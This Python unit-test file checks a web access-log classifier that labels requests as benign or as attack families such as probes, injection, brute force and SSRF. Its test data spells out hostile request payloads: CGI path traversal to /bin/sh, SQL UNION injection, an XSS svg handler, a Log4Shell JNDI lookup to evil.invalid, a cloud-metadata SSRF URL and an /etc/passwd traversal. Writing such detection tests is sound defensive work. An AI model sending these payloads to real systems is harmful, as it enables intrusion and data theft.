"""Unit tests for weak-supervision labeling and attack-family grouping."""

from __future__ import annotations

from log_ai.features import WindowFeatures
from log_ai.labeling import normalize_template_key, weak_label_record
from log_ai.parser import parse_access_line
from log_ai.site_profile import SiteProfile


def _label(
    *,
    method: str = "GET",
    target: str = "/",
    status: int = 200,
    ua: str = "Mozilla/5.0",
    raw_req: str | None = None,
    window: WindowFeatures | None = None,
):
    req_str = raw_req if raw_req is not None else f"{method} {target} HTTP/1.1"
    line = f'192.0.2.10 - - [20/Nov/2026:00:44:05 +0100] "{req_str}" {status} 150 "-" "{ua}"'
    rec = parse_access_line(line, profile=SiteProfile())
    win = window or WindowFeatures(reqs=1, err_rate=1.0 if status >= 400 else 0.0, auth_err=0, uniq_paths=1)
    return weak_label_record(rec, win, profile=SiteProfile()), rec


def test_benign_routes_and_hard_negatives() -> None:
    # Static site, RSS PUT & benign 500, isolated RSS 401, WebDAV PROPFIND, /images/ 403
    assert _label(target="/blog/hello/", status=200)[0].label == "benign"
    assert _label(method="PUT", target="/rss/v1/entries", status=204)[0].label == "benign"
    assert _label(target="/rss/v1/entries/123/fetch-content", status=500)[0].label == "benign"
    assert (
        _label(
            method="POST",
            target="/rss/accounts/ClientLogin",
            status=401,
            window=WindowFeatures(reqs=3, err_rate=1.0, auth_err=3, uniq_paths=1),
        )[0].label
        == "benign"
    )
    assert _label(method="PROPFIND", target="/webdav/", status=207)[0].label == "benign"
    assert _label(target="/images/", status=403)[0].label == "benign"
    assert _label(target="/.well-known/acme-challenge/abc", status=200)[0].label == "benign"
    # Self-host absolute URI is benign, not open proxy
    assert _label(target="http://example.com/", status=301)[0].label == "benign"


def test_http_301_attack_probes_are_not_treated_as_benign() -> None:
    d1, _ = _label(target="/wp-admin/install.php", status=301)
    d2, _ = _label(target="/.env", status=301)
    d3, _ = _label(target="/backup/db.sql", status=301)
    assert d1.label == "secret_cms_probe" and d1.family == "probe:wordpress"
    assert d2.label == "secret_cms_probe" and d2.family == "probe:dotenv"
    assert d3.label == "secret_cms_probe" and d3.family == "probe:backup_archive"


def test_protocol_abuse_and_rce_and_injection_and_ssrf() -> None:
    assert _label(raw_req=r"Gh0st\xAD\x00\x00", status=400)[0].label == "protocol_abuse"
    assert _label(raw_req="PRI * HTTP/2.0", status=400)[0].label == "protocol_abuse"

    rce, _ = _label(target="/cgi-bin/.%2e/.%2e/bin/sh", status=400)
    assert rce.label == "path_traversal_rce"
    assert rce.family == "rce:cgi_exploit"

    sqli, _ = _label(target="/?id=1'+UNION+SELECT+1,2--", status=200)
    assert sqli.label == "injection_sqli_xss"
    assert sqli.family == "injection:sqli_union"

    xss, _ = _label(target="/?q=%27%3E%3Csvg%2fonload=confirm(1)%3E", status=200)
    assert xss.label == "injection_sqli_xss"
    assert xss.family == "injection:xss_event_handler"

    jndi_ua, _ = _label(target="/", ua="${jndi:ldap://evil.invalid/a}", status=200)
    assert jndi_ua.label == "injection_sqli_xss"
    assert jndi_ua.family == "injection:jndi_log4shell"

    proxy, _ = _label(method="CONNECT", target="other.invalid:443", status=400)
    assert proxy.label == "open_proxy_ssrf"

    ssrf, _ = _label(target="/?url=http://169.254.169.254/latest/meta-data/", status=200)
    assert ssrf.label == "open_proxy_ssrf"


def test_auth_bruteforce_requires_window_burst_and_avoids_normal_rss_200_spillover() -> None:
    burst_win = WindowFeatures(reqs=10, err_rate=0.9, auth_err=8, uniq_paths=1)
    dec, _ = _label(method="POST", target="/rss/accounts/ClientLogin", status=401, window=burst_win)
    assert dec.label == "auth_bruteforce_abuse"
    assert dec.family == "auth:rss_burst"

    # Post-burst 200 on explicit login or WebDAV auth endpoint is flagged as compromise
    dec_login_200, _ = _label(
        method="POST", target="/rss/accounts/ClientLogin", status=200, window=burst_win
    )
    assert dec_login_200.label == "auth_bruteforce_abuse"

    dec_dav_200, _ = _label(
        method="PROPFIND", target="/webdav/", status=200, window=burst_win
    )
    assert dec_dav_200.label == "auth_bruteforce_abuse"

    # Normal GET /rss/v1/entries 200 from a shared NAT IP after a burst stays benign
    dec_rss_get, _ = _label(
        method="GET", target="/rss/v1/entries", status=200, window=burst_win
    )
    assert dec_rss_get.label == "benign"

    # Raw (un-decoded) percent-encoded payload in User-Agent is also matched symmetrically
    dec_raw_ua, _ = _label(
        target="/", ua="Mozilla/5.0 %2e%2e/etc/passwd", status=200
    )
    assert dec_raw_ua.label == "path_traversal_rce"


def test_recon_scanners_and_405_root_probes() -> None:
    assert (
        _label(target="/", ua="Mozilla/5.0 (compatible; CensysInspect/1.1)", status=200)[0].label
        == "recon_scanner"
    )
    assert _label(method="POST", target="/", status=405)[0].label == "recon_scanner"
    assert (
        _label(
            target="/random-unseen-dir",
            status=404,
            window=WindowFeatures(reqs=12, err_rate=0.92, auth_err=0, uniq_paths=10),
        )[0].label
        == "recon_scanner"
    )


def test_normalize_template_key_groups_similar_probes() -> None:
    d1, r1 = _label(target="/wp-content/a.php", status=404)
    d2, r2 = _label(target="/wp-content/b.php", status=404)
    assert normalize_template_key(r1, d1) == normalize_template_key(r2, d2)
